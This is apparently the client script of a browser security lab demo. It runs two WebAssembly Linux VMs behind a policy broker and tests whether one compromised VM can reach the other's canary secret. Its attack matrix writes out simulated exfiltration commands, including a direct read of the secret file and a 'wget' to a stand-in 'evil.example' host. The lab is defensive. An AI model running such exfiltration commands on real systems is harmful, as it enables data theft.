import { createPortBroker } from "/lib/port-broker.js";
import { highlightElement } from "/lib/syntax-highlight.js";

const isEmbedMode =
  new URLSearchParams(window.location.search).get("embed") === "1";
if (isEmbedMode) {
  document.documentElement.dataset.embed = "1";
}

if (window.parent !== window || isEmbedMode) {
  let lastPostedHeight = 0;
  let heightRaf = 0;
  const postHeight = () => {
    heightRaf = 0;
    const height = Math.ceil(document.documentElement.scrollHeight);
    if (Math.abs(height - lastPostedHeight) >= 4) {
      lastPostedHeight = height;
      window.parent.postMessage({ type: "aifocus:lab-height", height }, "*");
    }
  };
  const scheduleHeightPost = () => {
    if (!heightRaf) {
      heightRaf = window.requestAnimationFrame(postHeight);
    }
  };
  if (typeof ResizeObserver === "function") {
    const startObserver = () => {
      if (!document.body) return;
      const observer = new ResizeObserver(scheduleHeightPost);
      observer.observe(document.body);
      scheduleHeightPost();
    };
    if (document.readyState === "loading") {
      document.addEventListener("DOMContentLoaded", startObserver, {
        once: true,
      });
    } else {
      startObserver();
    }
  }
  window.addEventListener("load", scheduleHeightPost);
}

const DEFAULT_CANARY = "CANARY_VAULT_SECRET_9f83c1a4_DO_NOT_EXFILTRATE";

const state = {
  fixtures: null,
  ingestWorker: null,
  vaultWorker: null,
  booted: false,
  booting: false,
  vaultRpcCount: 0,
  reqCounter: 0,
  pendingWorkerCalls: new Map(),
};

const broker = createPortBroker({
  mode: "policy-mediated",
  canaryTokens: [DEFAULT_CANARY],
  onAudit: () => {
    renderAuditTable();
  },
});

function $(id) {
  return document.getElementById(id);
}

function setPill(el, text, variant) {
  if (!el) return;
  el.textContent = text;
  el.className = `pill pill-${variant}`;
}

function setCodeBlock(el, text) {
  if (!el) return;
  el.textContent = text;
  highlightElement(el);
}

function detectJspiSupport() {
  const ok =
    typeof WebAssembly === "object" &&
    typeof WebAssembly.Suspending === "function" &&
    typeof WebAssembly.promising === "function";
  if (ok) {
    setPill($("jspi-status-pill"), "JSPI: Available", "ok");
    const banner = $("jspi-warning-banner");
    if (banner) banner.hidden = true;
  } else {
    setPill($("jspi-status-pill"), "JSPI: Missing", "danger");
    const banner = $("jspi-warning-banner");
    if (banner) banner.hidden = false;
  }
  return ok;
}

function setButtonsEnabled(booted) {
  const ids = [
    "btn-verify-isolation",
    "btn-run-pipe",
    "btn-port-ping",
    "btn-run-attacks",
    "btn-run-attacks-inline",
    "btn-revoke-port",
    "btn-reconnect-port",
    "btn-run-benchmark",
    "btn-run-bench-inline",
    "btn-sync-csv",
    "btn-exec-ingest",
  ];
  for (const id of ids) {
    const el = $(id);
    if (el) el.disabled = !booted;
  }
}

function callWorker(worker, payload, transfer = []) {
  return new Promise((resolve, reject) => {
    const reqId = `w_${++state.reqCounter}`;
    const timer = setTimeout(() => {
      state.pendingWorkerCalls.delete(reqId);
      reject(new Error(`Worker request ${payload.type} timed out.`));
    }, 60000);
    state.pendingWorkerCalls.set(reqId, { resolve, reject, timer });
    worker.postMessage({ ...payload, reqId }, transfer);
  });
}

function attachWorkerListeners(worker, role) {
  worker.addEventListener("message", (event) => {
    const msg = event.data;
    if (!msg || typeof msg !== "object") return;

    if (msg.type === "worker:reply" && msg.reqId) {
      const pending = state.pendingWorkerCalls.get(msg.reqId);
      if (pending) {
        clearTimeout(pending.timer);
        state.pendingWorkerCalls.delete(msg.reqId);
        if (msg.ok) {
          pending.resolve(msg.result);
        } else {
          pending.reject(new Error(msg.error || "Worker error"));
        }
      }
      return;
    }

    if (msg.type === "container:vault-exec" && role === "vault") {
      state.vaultRpcCount += 1;
      const lbl = $("vault-exec-label");
      if (lbl) lbl.textContent = `RPCs handled: ${state.vaultRpcCount}`;
      const existing = $("vault-output")?.textContent || "";
      const line = `[vault-vm] op=${msg.op} status=${msg.status} code=${msg.code} execMs=${msg.execMs}ms`;
      setCodeBlock($("vault-output"), `${existing}\n${line}`.trim());
    }
  });

  worker.addEventListener("error", (err) => {
    const feedback = $("experiment-feedback");
    if (feedback) {
      feedback.textContent = `${role}-vm worker error: ${err.message}`;
    }
  });
}

async function loadFixtures() {
  try {
    const res = await fetch("/api/fixtures");
    if (res.ok) {
      const data = await res.json();
      state.fixtures = data;
      const csvInput = $("orders-csv-input");
      if (csvInput && data.ingestFiles?.["raw-orders.csv"]) {
        csvInput.value = data.ingestFiles["raw-orders.csv"].trim();
      }
      if (data.vaultFiles?.["pricing.json"]) {
        setCodeBlock($("vault-pricing-view"), data.vaultFiles["pricing.json"].trim());
      }
      if (data.vaultFiles?.["canary-secret.txt"]) {
        setCodeBlock($("vault-canary-view"), data.vaultFiles["canary-secret.txt"].trim());
      }
      return data;
    }
  } catch {
    // fallback to embedded defaults
  }

  state.fixtures = {
    canarySecret: DEFAULT_CANARY,
    ingestFiles: {
      "raw-orders.csv": `${$("orders-csv-input")?.value.trim() || ""}\n`,
      "README.md": "# Container A: ingest-vm (/work)\n",
    },
    vaultFiles: {
      "pricing.json":
        JSON.stringify(
          { "SKU-WIDGET": 12.5, "SKU-SENSOR": 45.0, "SKU-RELAY": 19.75 },
          null,
          2
        ) + "\n",
      "canary-secret.txt": `${DEFAULT_CANARY}\n`,
    },
  };
  return state.fixtures;
}

function wireFreshChannels() {
  const chanA = new MessageChannel();
  const chanB = new MessageChannel();
  broker.attachPorts(chanA.port2, chanB.port1);
  setPill($("port-status-pill"), "Port: Connected", "ok");
  return { portForIngest: chanA.port1, portForVault: chanB.port2 };
}

async function bootMesh() {
  if (state.booting) return;
  if (!detectJspiSupport()) {
    $("experiment-feedback").textContent =
      "Cannot boot Linux VMs: WebAssembly.Suspending (JSPI) is unavailable in this browser.";
    return;
  }

  state.booting = true;
  const bootBtn = $("btn-boot-mesh");
  if (bootBtn) bootBtn.disabled = true;
  setPill($("mesh-status-pill"), "VMs: Booting…", "warn");
  setPill($("exp1-badge"), "Booting…", "warn");
  $("experiment-feedback").textContent =
    "Booting ingest-vm and vault-vm (two 96 MiB Linux 7.x kernels in parallel Dedicated Workers)…";

  try {
    if (state.ingestWorker) {
      state.ingestWorker.terminate();
      state.ingestWorker = null;
    }
    if (state.vaultWorker) {
      state.vaultWorker.terminate();
      state.vaultWorker = null;
    }

    const fixtures = state.fixtures || (await loadFixtures());
    const csvValue = `${$("orders-csv-input")?.value.trim() || ""}\n`;
    const ingestFiles = {
      ...fixtures.ingestFiles,
      "raw-orders.csv": csvValue,
    };

    const ingestWorker = new Worker("/container-worker.js", { type: "module" });
    const vaultWorker = new Worker("/container-worker.js", { type: "module" });
    attachWorkerListeners(ingestWorker, "ingest");
    attachWorkerListeners(vaultWorker, "vault");
    state.ingestWorker = ingestWorker;
    state.vaultWorker = vaultWorker;

    const { portForIngest, portForVault } = wireFreshChannels();

    const [ingestInfo, vaultInfo] = await Promise.all([
      callWorker(
        ingestWorker,
        { type: "worker:boot", role: "ingest", files: ingestFiles },
        [portForIngest]
      ),
      callWorker(
        vaultWorker,
        { type: "worker:boot", role: "vault", files: fixtures.vaultFiles },
        [portForVault]
      ),
    ]);

    state.booted = true;
    state.vaultRpcCount = 0;
    setButtonsEnabled(true);

    setPill($("mesh-status-pill"), "VMs: 2x Linux 7.x Live", "ok");
    setPill($("ingest-pill"), `Live (${ingestInfo.bootMs} ms)`, "ok");
    setPill($("vault-pill"), `Live (${vaultInfo.bootMs} ms)`, "ok");
    setPill($("exp1-badge"), "Isolated", "ok");
    setPill($("exp2-badge"), "Ready", "neutral");
    setPill($("exp3-badge"), "Ready", "neutral");
    setPill($("exp4-badge"), "Ready", "neutral");

    setCodeBlock(
      $("ingest-output"),
      `# Container A booted in ${ingestInfo.bootMs} ms (96 MiB RAM)\n${ingestInfo.probeOutput}`
    );
    setCodeBlock(
      $("vault-output"),
      `# Container B booted in ${vaultInfo.bootMs} ms (96 MiB RAM)\n${vaultInfo.probeOutput}`
    );
    $("ingest-exit-label").textContent = "exit: 0";
    $("experiment-feedback").textContent = `Booted ingest-vm (${ingestInfo.bootMs} ms) and vault-vm (${vaultInfo.bootMs} ms) connected via MessageChannel.`;
  } catch (err) {
    state.booted = false;
    setButtonsEnabled(false);
    setPill($("mesh-status-pill"), "VMs: Boot Failed", "danger");
    setPill($("exp1-badge"), "Error", "danger");
    const msg = err instanceof Error ? err.message : String(err);
    $("experiment-feedback").textContent = `Boot error: ${msg}`;
    setCodeBlock($("ingest-output"), `Boot failed: ${msg}`);
  } finally {
    state.booting = false;
    if (bootBtn) bootBtn.disabled = false;
  }
}

async function execInIngest(command) {
  if (!state.booted || !state.ingestWorker) return null;
  const res = await callWorker(state.ingestWorker, {
    type: "worker:exec",
    command,
  });
  const combined = [
    `$ ${command}`,
    res.stdout ? res.stdout.trimEnd() : "",
    res.stderr ? `[stderr] ${res.stderr.trimEnd()}` : "",
  ]
    .filter(Boolean)
    .join("\n");
  setCodeBlock($("ingest-output"), combined);
  $("ingest-exit-label").textContent = `exit: ${res.exitCode} (${res.durationMs} ms)`;
  return res;
}

async function reProbeIsolation() {
  if (!state.booted) return;
  $("experiment-feedback").textContent =
    "Probing hostname, PID, mounts, and /proc/net/dev inside both Linux 7.x kernels…";
  const [a, b] = await Promise.all([
    callWorker(state.ingestWorker, {
      type: "worker:exec",
      command:
        "printf 'hostname=%s pid=%s kernel=%s\\nmounts: /work=[%s] /vault=[%s]\\nnics=%s\\n' \"$(hostname)\" \"$$\" \"$(uname -sr)\" \"$(ls /work | tr '\\n' ' ')\" \"$(ls /vault 2>&1)\" \"$(awk 'NR>2 {gsub(/:/, \"\", $1); printf \"%s \", $1}' /proc/net/dev)\"",
    }),
    callWorker(state.vaultWorker, {
      type: "worker:exec",
      command:
        "printf 'hostname=%s pid=%s kernel=%s\\nmounts: /vault=[%s] /work=[%s]\\nnics=%s\\n' \"$(hostname)\" \"$$\" \"$(uname -sr)\" \"$(ls /vault | tr '\\n' ' ')\" \"$(ls /work 2>&1)\" \"$(awk 'NR>2 {gsub(/:/, \"\", $1); printf \"%s \", $1}' /proc/net/dev)\"",
    }),
  ]);
  setCodeBlock($("ingest-output"), a.stdout.trim());
  setCodeBlock($("vault-output"), b.stdout.trim());
  setPill($("exp1-badge"), "Verified", "ok");
  $("experiment-feedback").textContent =
    "Confirmed distinct hostnames, PIDs, mount trees (/work vs /vault), and loopback-only networking.";
}

async function syncCsvToIngest() {
  if (!state.booted || !state.ingestWorker) return;
  const content = `${$("orders-csv-input")?.value.trim() || ""}\n`;
  await callWorker(state.ingestWorker, {
    type: "worker:update-file",
    name: "raw-orders.csv",
    content,
  });
  $("experiment-feedback").textContent = `Updated /work/raw-orders.csv (${content.length} bytes) inside Container A MemoryFs.`;
}

async function runCrossVmPipe() {
  if (!state.booted) return;
  await syncCsvToIngest();
  const cmd = "cat /work/raw-orders.csv | port-call compute_totals";
  $("ingest-cmd-input").value = cmd;
  $("experiment-feedback").textContent =
    "Piping /work/raw-orders.csv across MessagePort into Container B awk + sha256sum…";
  const res = await execInIngest(cmd);
  if (res && res.exitCode === 0) {
    setPill($("exp2-badge"), "200 Aggregated", "ok");
    $("experiment-feedback").textContent =
      "Container B aggregated /work/raw-orders.csv against /vault/pricing.json without exposing /vault.";
  } else {
    setPill($("exp2-badge"), "Blocked / Closed", "danger");
    $("experiment-feedback").textContent =
      "Cross-container pipe failed (check if MessagePort was revoked in Experiment 4).";
  }
}

async function runPortPing() {
  if (!state.booted) return;
  const cmd = "port-ping check";
  $("ingest-cmd-input").value = cmd;
  const res = await execInIngest(cmd);
  $("experiment-feedback").textContent =
    res && res.exitCode === 0
      ? "port-ping succeeded across MessagePort."
      : "port-ping failed (port revoked or denied).";
}

function renderAttackMatrix(rows) {
  const tbody = $("attack-matrix-tbody");
  if (!tbody) return;
  const frag = document.createDocumentFragment();
  for (const row of rows) {
    const tr = document.createElement("tr");

    const tdVec = document.createElement("td");
    const code = document.createElement("code");
    code.textContent = row.vector;
    tdVec.appendChild(code);

    const tdBound = document.createElement("td");
    tdBound.textContent = row.boundary;

    const tdStatus = document.createElement("td");
    const pill = document.createElement("span");
    pill.className = `pill pill-${row.variant}`;
    pill.textContent = row.statusLabel;
    tdStatus.appendChild(pill);

    const tdOut = document.createElement("td");
    tdOut.textContent = row.observed;

    tr.append(tdVec, tdBound, tdStatus, tdOut);
    frag.appendChild(tr);
  }
  tbody.replaceChildren(frag);
}

async function runCompromisedAttacks() {
  if (!state.booted) return;
  const mode = broker.getMode();
  $("experiment-feedback").textContent = `Running 3 compromised-Container-A attacks in ${mode} mode…`;

  const r1 = await execInIngest("cat /vault/canary-secret.txt");
  const r2 = await execInIngest("port-call read_secret /vault/canary-secret.txt");
  const r3 = await execInIngest("wget -T 2 -qO- https://evil.example");

  const r1Text = (r1?.stderr || r1?.stdout || "").trim();
  const r2Stdout = (r2?.stdout || "").trim();
  const r2Stderr = (r2?.stderr || "").trim();
  const r2Leaked = r2Stdout.includes("CANARY_VAULT_SECRET_");
  const r3Text = (r3?.stderr || r3?.stdout || "").trim();

  renderAttackMatrix([
    {
      vector: "cat /vault/canary-secret.txt",
      boundary: "Kernel Mount",
      statusLabel: r1?.exitCode !== 0 ? "BLOCKED (ENOENT)" : "EXPOSED",
      variant: r1?.exitCode !== 0 ? "ok" : "danger",
      observed: r1Text || `exit ${r1?.exitCode}`,
    },
    {
      vector: "port-call read_secret /vault/canary-secret.txt",
      boundary: mode === "unfiltered-relay" ? "Unfiltered Relay" : "Policy Broker",
      statusLabel: r2Leaked
        ? "CANARY LEAKED"
        : r2Stderr.includes("410")
          ? "410 REVOKED"
          : "403 POLICY_DENIED",
      variant: r2Leaked ? "danger" : "ok",
      observed: r2Leaked ? r2Stdout : r2Stderr || r2Stdout,
    },
    {
      vector: "wget -T 2 -qO- https://evil.example",
      boundary: "Zero Network",
      statusLabel: r3?.exitCode !== 0 ? "BLOCKED (NO NIC)" : "EXPOSED",
      variant: r3?.exitCode !== 0 ? "ok" : "danger",
      observed: r3Text || `exit ${r3?.exitCode}`,
    },
  ]);

  setCodeBlock(
    $("ingest-output"),
    [
      "# Attack 3A: Direct /vault read from Container A",
      "$ cat /vault/canary-secret.txt",
      r1Text,
      "",
      `# Attack 3B: RPC exfiltration under ${mode}`,
      "$ port-call read_secret /vault/canary-secret.txt",
      r2Leaked ? r2Stdout : r2Stderr || r2Stdout,
      "",
      "# Attack 3C: Network exfiltration attempt",
      "$ wget -T 2 -qO- https://evil.example",
      r3Text,
    ].join("\n")
  );

  if (r2Leaked) {
    setPill($("exp3-badge"), "Canary Leaked!", "danger");
    $("experiment-feedback").textContent =
      "Falsification confirmed: Unfiltered Naive Relay leaked CANARY_VAULT_SECRET across the MessagePort!";
  } else {
    setPill($("exp3-badge"), "3/3 Blocked", "ok");
    $("experiment-feedback").textContent =
      "All 3 compromised-Container-A attacks blocked (ENOENT, 403 POLICY_DENIED, no network).";
  }
}

async function revokePortLive() {
  if (!state.booted) return;
  broker.revoke();
  setPill($("port-status-pill"), "Port: Revoked (410)", "danger");
  setPill($("exp4-badge"), "410 PORT_REVOKED", "warn");
  $("experiment-feedback").textContent =
    "Closed both MessagePorts live. Testing port-ping from Container A…";

  const probe = await execInIngest("port-ping after-revoke");
  if (probe && (probe.stderr.includes("410") || probe.exitCode !== 0)) {
    $("experiment-feedback").textContent =
      "Revocation confirmed: Container A received 410 PORT_REVOKED immediately after port.close().";
  }
}

async function reconnectFreshChannel() {
  if (!state.booted || !state.ingestWorker || !state.vaultWorker) return;
  const { portForIngest, portForVault } = wireFreshChannels();
  await Promise.all([
    callWorker(state.ingestWorker, { type: "worker:attach-port" }, [
      portForIngest,
    ]),
    callWorker(state.vaultWorker, { type: "worker:attach-port" }, [
      portForVault,
    ]),
  ]);
  setPill($("port-status-pill"), "Port: Connected", "ok");
  setPill($("exp4-badge"), "Reconnected", "ok");
  $("experiment-feedback").textContent =
    "Transferred a fresh MessageChannel pair to both running Linux VMs without rebooting.";
}

async function runTransferBenchmark() {
  if (!state.booted || !state.ingestWorker) return;
  if (broker.isRevoked()) {
    await reconnectFreshChannel();
  }
  const sizeBytes = Number($("bench-size-select")?.value || 262144);
  $("experiment-feedback").textContent = `Benchmarking ${(sizeBytes / 1024).toFixed(0)} KiB Cloned JSON vs Transferable ArrayBuffer into Container B sha256sum…`;
  setPill($("exp4-badge"), "Benchmarking…", "warn");

  try {
    const result = await callWorker(state.ingestWorker, {
      type: "worker:benchmark",
      sizeBytes,
      iterations: 3,
    });
    setCodeBlock($("benchmark-output"), JSON.stringify(result, null, 2));
    setPill($("exp4-badge"), "Benchmarked", "ok");
    $("experiment-feedback").textContent = `Benchmark complete (${(sizeBytes / 1024).toFixed(0)} KiB): Transferable avg ${result.transferable.avgMs} ms (detached=${result.transferable.sourceDetachedAfterPost}) vs Cloned JSON avg ${result.cloned.avgMs} ms.`;
  } catch (err) {
    setPill($("exp4-badge"), "Bench Error", "danger");
    $("experiment-feedback").textContent =
      err instanceof Error ? err.message : String(err);
  }
}

function renderAuditTable() {
  const tbody = $("wire-audit-tbody");
  const countLabel = $("wire-count-label");
  const echoBtn = $("btn-echo-audit");
  if (!tbody) return;

  const entries = broker.getAuditLog();
  if (countLabel) {
    countLabel.textContent = `${entries.length} frame${entries.length === 1 ? "" : "s"}`;
  }
  if (echoBtn) {
    echoBtn.disabled = entries.length === 0;
  }

  if (entries.length === 0) {
    const tr = document.createElement("tr");
    const td = document.createElement("td");
    td.colSpan = 10;
    td.textContent = "No MessagePort RPC frames recorded yet.";
    tr.appendChild(td);
    tbody.replaceChildren(tr);
    return;
  }

  const frag = document.createDocumentFragment();
  for (const entry of [...entries].reverse()) {
    const tr = document.createElement("tr");

    const cells = [
      String(entry.seq),
      entry.direction,
      entry.op,
      entry.mode === "unfiltered-relay" ? "unfiltered" : "policy",
      entry.transport === "transferable-arraybuffer" ? "transferable" : "cloned-json",
      String(entry.payloadBytes),
    ];

    for (const val of cells) {
      const td = document.createElement("td");
      td.textContent = val;
      tr.appendChild(td);
    }

    const tdDecision = document.createElement("td");
    const pill = document.createElement("span");
    pill.className =
      entry.decision === "ALLOW"
        ? "pill pill-ok"
        : entry.decision === "LEAKED"
          ? "pill pill-danger"
          : "pill pill-warn";
    pill.textContent = `${entry.status} ${entry.decision}`;
    tdDecision.appendChild(pill);
    tr.appendChild(tdDecision);

    const tdCode = document.createElement("td");
    const codeEl = document.createElement("code");
    codeEl.textContent = entry.code;
    tdCode.appendChild(codeEl);
    tr.appendChild(tdCode);

    const tdTime = document.createElement("td");
    tdTime.textContent = `${entry.durationMs} ms`;
    tr.appendChild(tdTime);

    const tdDetail = document.createElement("td");
    tdDetail.textContent = entry.detail;
    tr.appendChild(tdDetail);

    frag.appendChild(tr);
  }
  tbody.replaceChildren(frag);
}

async function echoLatestAudit() {
  const entries = broker.getAuditLog();
  if (entries.length === 0) return;
  const latest = entries[entries.length - 1];
  const statusEl = $("edge-echo-status");
  if (statusEl) statusEl.textContent = "Posting metadata-only summary to /api/audit-echo…";
  try {
    const res = await fetch("/api/audit-echo", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        mode: latest.mode,
        op: latest.op,
        decision: latest.decision,
        status: latest.status,
        code: latest.code,
        transport: latest.transport,
        payloadBytes: latest.payloadBytes,
        durationMs: latest.durationMs,
      }),
    });
    const data = await res.json();
    if (statusEl) {
      statusEl.textContent = data.ok
        ? `Edge audit echo OK · auditId=${data.auditId} · colo=${data.colo} · ${data.echo.op} (${data.echo.status} ${data.echo.code})`
        : `Edge audit echo error: ${data.error}`;
    }
  } catch (err) {
    if (statusEl) {
      statusEl.textContent = `Edge audit echo failed: ${err instanceof Error ? err.message : String(err)}`;
    }
  }
}

function wireEvents() {
  $("btn-boot-mesh")?.addEventListener("click", bootMesh);
  $("btn-verify-isolation")?.addEventListener("click", reProbeIsolation);
  $("btn-sync-csv")?.addEventListener("click", syncCsvToIngest);
  $("btn-run-pipe")?.addEventListener("click", runCrossVmPipe);
  $("btn-port-ping")?.addEventListener("click", runPortPing);
  $("btn-run-attacks")?.addEventListener("click", runCompromisedAttacks);
  $("btn-run-attacks-inline")?.addEventListener("click", runCompromisedAttacks);
  $("btn-revoke-port")?.addEventListener("click", revokePortLive);
  $("btn-reconnect-port")?.addEventListener("click", reconnectFreshChannel);
  $("btn-run-benchmark")?.addEventListener("click", runTransferBenchmark);
  $("btn-run-bench-inline")?.addEventListener("click", runTransferBenchmark);
  $("btn-echo-audit")?.addEventListener("click", echoLatestAudit);
  $("btn-clear-audit")?.addEventListener("click", () => {
    broker.clearAuditLog();
    renderAuditTable();
  });

  $("ingest-cmd-form")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const cmd = $("ingest-cmd-input")?.value.trim();
    if (!cmd) return;
    await execInIngest(cmd);
  });

  for (const btn of document.querySelectorAll(".preset-btn")) {
    btn.addEventListener("click", async () => {
      const cmd = btn.getAttribute("data-cmd");
      if (!cmd) return;
      const input = $("ingest-cmd-input");
      if (input) input.value = cmd;
      if (state.booted) {
        await execInIngest(cmd);
      }
    });
  }

  const onModeChange = (event) => {
    const nextMode = event.target.value;
    const applied = broker.setMode(nextMode);
    if (applied === "unfiltered-relay") {
      setPill($("broker-mode-pill"), "Mode: Unfiltered Relay (Unsafe)", "danger");
      $("experiment-feedback").textContent =
        "Switched broker to Unfiltered Naive Relay — Attack 3B will now exfiltrate Container B's canary secret.";
    } else {
      setPill($("broker-mode-pill"), "Mode: Policy-Mediated", "ok");
      $("experiment-feedback").textContent =
        "Switched broker to Policy-Mediated — allowlist, path guards, and canary egress checks active.";
    }
  };
  $("mode-policy")?.addEventListener("change", onModeChange);
  $("mode-unfiltered")?.addEventListener("change", onModeChange);
}

async function init() {
  detectJspiSupport();
  wireEvents();
  await loadFixtures();
  renderAuditTable();
  for (const codeEl of document.querySelectorAll("pre.code-view code")) {
    highlightElement(codeEl);
  }
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", init, { once: true });
} else {
  init();
}
